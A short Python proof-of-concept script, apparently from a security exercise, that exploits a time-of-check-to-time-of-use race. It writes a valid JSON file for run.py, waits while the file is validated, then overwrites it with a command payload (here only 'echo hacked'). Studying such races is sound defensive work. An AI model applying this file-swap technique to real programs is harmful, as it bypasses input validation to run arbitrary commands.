import json
import subprocess
import time

def generate_exploit():
    return json.dumps({'command' : 'echo hacked'}) 


def main(argv): 
    with open('example.json', 'r') as valid:
        data = valid.read()
        
    with open('foo', 'w') as copy: # Creates the input file of run.py
        copy.write(data)
        
    sb = subprocess.Popen(['python3', 'run.py', 'foo']) # Launch run.py using subprocess
    time.sleep(2) # Waits for validate_script() to parse the input file
    
    script = generate_exploit()
    with open('foo', 'w') as writer: # Overwrites the input file with the command we would like to execute
        writer.write(script)
        
    sb.wait() # Waits for run to finish

if __name__ == '__main__':

    import sys
    sys.exit(main(sys.argv))
